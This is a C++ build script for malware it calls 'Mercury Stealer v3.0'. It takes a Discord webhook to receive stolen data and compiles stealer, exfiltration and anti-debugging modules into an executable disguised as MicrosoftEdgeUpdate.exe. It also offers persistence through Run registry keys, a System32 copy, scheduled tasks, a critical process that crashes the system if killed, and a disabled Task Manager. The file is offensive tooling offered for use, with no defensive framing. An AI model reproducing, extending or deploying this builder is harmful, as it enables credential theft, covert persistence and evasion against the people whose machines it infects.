#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <cstdio>
#include <cstdlib>
#include <string>
#include <vector>
#include <fstream>
#include <iostream>
#include <sstream>
#include <algorithm>

static std::string BASE_DIR;
static std::string SRC_DIR;
static std::string BIN_DIR;
static std::string GPP = "g++.exe";
static std::string WINDRES = "windres.exe";
static std::string ASCII_PATH;

struct PersistOption {
    std::string key;
    std::string define;
    std::string desc;
};

static PersistOption PERSIST_OPTIONS[] = {
    {"1", "PERSIST_STARTUP",       "Startup Folder  (copy to Startup folder)"},
    {"2", "PERSIST_REGUSER",       "Registry HKCU   (HKCU\\Run)"},
    {"3", "PERSIST_REGHKLM",       "Registry HKLM   (HKLM\\Run, admin req)"},
    {"4", "PERSIST_SYS32",         "System32 Copy   (copy to System32, admin req)"},
    {"5", "PERSIST_SCHTASKS",      "Scheduled Task  (hourly schtasks, admin req)"},
    {"6", "PERSIST_CRITICAL",      "Critical Process (BSOD on kill, admin req)"},
    {"7", "PERSIST_BLOCK_TASKMGR", "Block Task Mgr  (disable taskmgr, admin req)"},
};
static const int PERSIST_COUNT = sizeof(PERSIST_OPTIONS) / sizeof(PERSIST_OPTIONS[0]);

static void setup_console() {
    SetConsoleOutputCP(CP_UTF8);
    SetConsoleCP(CP_UTF8);
    HANDLE hOut = GetStdHandle(STD_OUTPUT_HANDLE);
    DWORD mode = 0;
    if (GetConsoleMode(hOut, &mode)) {
        mode |= ENABLE_VIRTUAL_TERMINAL_PROCESSING;
        SetConsoleMode(hOut, mode);
    }
}

static std::string dirname(const std::string& path) {
    size_t pos = path.rfind('\\');
    if (pos == std::string::npos) pos = path.rfind('/');
    if (pos == std::string::npos) return ".";
    return path.substr(0, pos);
}

static void init_paths() {
    char buf[MAX_PATH];
    GetModuleFileNameA(NULL, buf, sizeof(buf));
    BASE_DIR = dirname(buf);
    SRC_DIR = BASE_DIR + "\\src";
    BIN_DIR = BASE_DIR + "\\bin";
    ASCII_PATH = BASE_DIR + "\\TEMPLATE\\HOW THE ASCII ART SHOULD LOOK.txt";
}

static std::string read_file(const std::string& path) {
    std::ifstream f(path, std::ios::binary);
    if (!f) return "";
    std::stringstream ss;
    ss << f.rdbuf();
    return ss.str();
}

static bool write_file(const std::string& path, const std::string& content) {
    std::ofstream f(path);
    if (!f) return false;
    f << content;
    return true;
}

static std::string trim(const std::string& s) {
    size_t start = s.find_first_not_of(" \t\r\n");
    if (start == std::string::npos) return "";
    size_t end = s.find_last_not_of(" \t\r\n");
    return s.substr(start, end - start + 1);
}

static std::string quote(const std::string& s) {
    return std::string("\"") + s + "\"";
}

static std::string read_line() {
    std::string result;
    HANDLE hIn = GetStdHandle(STD_INPUT_HANDLE);
    DWORD console_mode = 0;
    if (hIn != INVALID_HANDLE_VALUE && GetConsoleMode(hIn, &console_mode)) {
        wchar_t buf[4096];
        DWORD read = 0;
        if (ReadConsoleW(hIn, buf, 4096, &read, NULL) && read > 0) {
            if (read >= 2 && buf[read - 1] == L'\n') read--;
            if (read >= 1 && buf[read - 1] == L'\r') read--;
            buf[read] = 0;
            int len = WideCharToMultiByte(CP_UTF8, 0, buf, -1, NULL, 0, NULL, NULL);
            if (len > 0) {
                result.resize(len - 1);
                WideCharToMultiByte(CP_UTF8, 0, buf, -1, &result[0], len, NULL, NULL);
            }
        }
    } else {
        std::getline(std::cin, result);
    }
    return result;
}

static int run_cmd(const std::string& cmd, std::string& output) {
    output.clear();
    FILE* pipe = _popen((cmd + " 2>&1").c_str(), "r");
    if (!pipe) return -1;
    char buf[4096];
    while (fgets(buf, sizeof(buf), pipe)) output += buf;
    return _pclose(pipe);
}

static int run_cmd_verbose(const std::string& cmd, const std::string& label) {
    std::string output;
    int rc = run_cmd(cmd, output);
    if (!output.empty()) {
        std::istringstream stream(output);
        std::string line;
        while (std::getline(stream, line)) {
            std::string l = trim(line);
            if (!l.empty()) std::cout << "  " << l << std::endl;
        }
    }
    return rc;
}

static void detect_tools() {
    std::string where_out;
    run_cmd("where g++.exe 2>nul", where_out);
    std::string first_path = trim(where_out);
    if (!first_path.empty()) {
        size_t nl = first_path.find('\n');
        if (nl != std::string::npos) first_path = first_path.substr(0, nl);
        first_path = trim(first_path);
        if (!first_path.empty() && GetFileAttributesA(first_path.c_str()) != INVALID_FILE_ATTRIBUTES) {
            GPP = first_path;
            WINDRES = dirname(first_path) + "\\windres.exe";
            std::cout << "[+] Found g++: " << GPP << std::endl;
            return;
        }
    }

    const char* checks[] = {
        "C:\\msys64\\ucrt64\\bin\\g++.exe",
        "C:\\msys64\\mingw64\\bin\\g++.exe",
        "C:\\msys64\\ucrt64\\bin\\x86_64-w64-mingw32-g++.exe",
        "C:\\msys2\\ucrt64\\bin\\g++.exe",
    };
    for (auto p : checks) {
        if (GetFileAttributesA(p) != INVALID_FILE_ATTRIBUTES) {
            GPP = p;
            WINDRES = dirname(p) + "\\windres.exe";
            std::cout << "[+] Found g++: " << GPP << std::endl;
            return;
        }
    }

    std::cerr << "[-] Could not find g++. Make sure MSYS2/MinGW is installed." << std::endl;
}

static std::string gpp_cmd(const std::string& args) {
    return GPP + " " + args;
}

static std::string windres_cmd(const std::string& args) {
    return WINDRES + " " + args;
}

static std::vector<std::string> choose_persistence(const char* cli_persist) {
    std::vector<std::string> defines;

    if (cli_persist && strlen(cli_persist) > 0) {
        std::string p = cli_persist;
        if (p == "all") {
            for (int i = 0; i < PERSIST_COUNT; i++)
                defines.push_back(PERSIST_OPTIONS[i].define);
            return defines;
        }
        if (p == "none") return defines;

        std::istringstream ss(p);
        std::string token;
        while (std::getline(ss, token, ',')) {
            token = trim(token);
            for (int i = 0; i < PERSIST_COUNT; i++) {
                if (token == PERSIST_OPTIONS[i].key) {
                    defines.push_back(PERSIST_OPTIONS[i].define);
                    break;
                }
            }
        }
        return defines;
    }

    std::cout << "\n=== Persistence Methods ===" << std::endl;
    std::cout << "Select which persistence methods to enable (comma-separated)" << std::endl;
    std::cout << "Enter 'all' for all methods, or 'none' for no persistence" << std::endl;
    std::cout << std::endl;
    for (int i = 0; i < PERSIST_COUNT; i++) {
        std::cout << "  [" << PERSIST_OPTIONS[i].key << "] " << PERSIST_OPTIONS[i].desc << std::endl;
    }
    std::cout << std::endl;
    std::cout << "Choice: ";
    std::string choice = read_line();
    choice = trim(choice);
    std::transform(choice.begin(), choice.end(), choice.begin(), ::tolower);

    if (choice == "all") {
        for (int i = 0; i < PERSIST_COUNT; i++)
            defines.push_back(PERSIST_OPTIONS[i].define);
    } else if (choice == "none" || choice.empty()) {
    } else {
        std::istringstream ss(choice);
        std::string token;
        while (std::getline(ss, token, ',')) {
            token = trim(token);
            for (int i = 0; i < PERSIST_COUNT; i++) {
                if (token == PERSIST_OPTIONS[i].key) {
                    defines.push_back(PERSIST_OPTIONS[i].define);
                    break;
                }
            }
        }
    }
    return defines;
}

static std::string choose_webhook(const char* cli_url) {
    if (cli_url && strlen(cli_url) > 0) return cli_url;

    std::cout << "\n=== Discord Webhook ===" << std::endl;
    std::cout << "Enter Discord webhook URL: ";
    std::string url = read_line();
    url = trim(url);
    if (url.empty()) {
        std::cout << "No webhook entered." << std::endl;
    }
    return url;
}

static bool generate_config(const std::string& webhook_url) {
    std::string content = "#pragma once\n";
    content += "inline const wchar_t* WEBHOOK_URL = L\"" + webhook_url + "\";\n";
    std::string path = SRC_DIR + "\\config.hpp";

    // Escape backslashes and quotes for C++ wide string literal
    std::string escaped;
    for (char c : webhook_url) {
        if (c == '\\') escaped += "\\\\";
        else if (c == '"') escaped += "\\\"";
        else escaped += c;
    }
    content = "#pragma once\n";
    content += "inline const wchar_t* WEBHOOK_URL = L\"" + escaped + "\";\n";

    if (!write_file(path, content)) {
        std::cerr << "[-] Failed to write config.hpp" << std::endl;
        return false;
    }
    std::cout << "[+] Generated config.hpp" << std::endl;
    return true;
}

static bool build(const std::vector<std::string>& persist_defines) {
    CreateDirectoryA(BIN_DIR.c_str(), NULL);

    // Build -D flags
    std::string def_flags;
    for (auto& d : persist_defines)
        def_flags += " -D" + d;

    // Compile resource
    std::string rc_src = quote(SRC_DIR + "\\resource.rc");
    std::string rc_obj = quote(SRC_DIR + "\\resource.res");
    std::string cmd = windres_cmd("-i " + rc_src + " -O coff -o " + rc_obj);
    std::cout << "[*] Compiling resource..." << std::endl;
    if (run_cmd_verbose(cmd, "windres") != 0) {
        std::cerr << "[-] windres failed" << std::endl;
        return false;
    }
    std::cout << "[+] resource.res OK" << std::endl;

    // Common flags
    std::string common = " -Os -s -static -std=c++17 -fno-exceptions -fno-rtti -Wno-cast-function-type -Wno-missing-field-initializers";
    std::string inc = " -I" + quote(SRC_DIR);

    // Compile each source
    const char* sources[] = {"main.cpp", "antidebug.cpp", "stealer.cpp", "exfil.cpp"};
    std::string objs;

    for (auto src_name : sources) {
        std::string src_str(src_name);
        std::string obj_str = src_str;
        size_t dot = obj_str.rfind(".cpp");
        if (dot != std::string::npos) obj_str.replace(dot, 4, ".o");
        std::string src_path = quote(SRC_DIR + "\\" + src_str);
        std::string obj_path = quote(SRC_DIR + "\\" + obj_str);
        cmd = gpp_cmd(common + def_flags + inc + " -c -o " + obj_path + " " + src_path);

        std::cout << "[*] Compiling " << src_name << "..." << std::endl;
        if (run_cmd_verbose(cmd, src_name) != 0) {
            std::cerr << "[-] Failed to compile " << src_name << std::endl;
            return false;
        }
        std::cout << "[+] " << src_name << " OK" << std::endl;
        objs += " " + obj_path;
    }

    // Link
    std::string target = quote(BIN_DIR + "\\MicrosoftEdgeUpdate.exe");
    std::string libs = " -lwinhttp -lwininet -liphlpapi -lcrypt32 -lws2_32 -lshlwapi -lole32 -lgdi32 -lgdiplus -ladvapi32 -luser32 -static";
    cmd = gpp_cmd(common + " -mwindows -o " + target + objs + " " + rc_obj + libs);

    std::cout << "[*] Linking..." << std::endl;
    if (run_cmd_verbose(cmd, "link") != 0) {
        std::cerr << "[-] Linking failed" << std::endl;
        return false;
    }

    std::string bin_path = BIN_DIR + "\\MicrosoftEdgeUpdate.exe";
    HANDLE hFile = CreateFileA(bin_path.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER size;
        GetFileSizeEx(hFile, &size);
        CloseHandle(hFile);
        std::cout << "\n[+] Build complete: " << bin_path << " (" << (size.QuadPart / 1024.0) << " KB)" << std::endl;
    } else {
        std::cout << "\n[+] Build complete: " << bin_path << std::endl;
    }
    return true;
}

int main(int argc, char* argv[]) {
    setup_console();
    init_paths();

    // Show ASCII art
    std::string ascii = read_file(ASCII_PATH);
    if (ascii.empty()) {
        std::cout << "MERCURY STEALER v3.0" << std::endl;
    } else {
        std::cout << ascii;
    }
    std::cout << "                     Mercury Stealer v3.0 - Build Script" << std::endl;
    std::cout << "                     =============================================" << std::endl;

    detect_tools();

    // Parse CLI args
    const char* cli_webhook = NULL;
    const char* cli_persist = NULL;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--webhook") == 0 && i + 1 < argc) cli_webhook = argv[++i];
        else if (strcmp(argv[i], "--persist") == 0 && i + 1 < argc) cli_persist = argv[++i];
    }

    std::string webhook = choose_webhook(cli_webhook);
    if (webhook.empty()) {
        std::cerr << "[-] A Discord webhook URL is required (--webhook or interactive prompt)." << std::endl;
        system("pause");
        return 1;
    }
    auto persist = choose_persistence(cli_persist);

    std::cout << "\n[+] Webhook URL: " << webhook << std::endl;
    std::cout << "[+] Persistence: ";
    if (persist.empty()) std::cout << "none";
    else {
        for (size_t i = 0; i < persist.size(); i++) {
            if (i > 0) std::cout << ", ";
            std::cout << persist[i];
        }
    }
    std::cout << std::endl;

    if (!generate_config(webhook)) { system("pause"); return 1; }
    if (!build(persist)) { system("pause"); return 1; }

    system("pause");
    return 0;
}
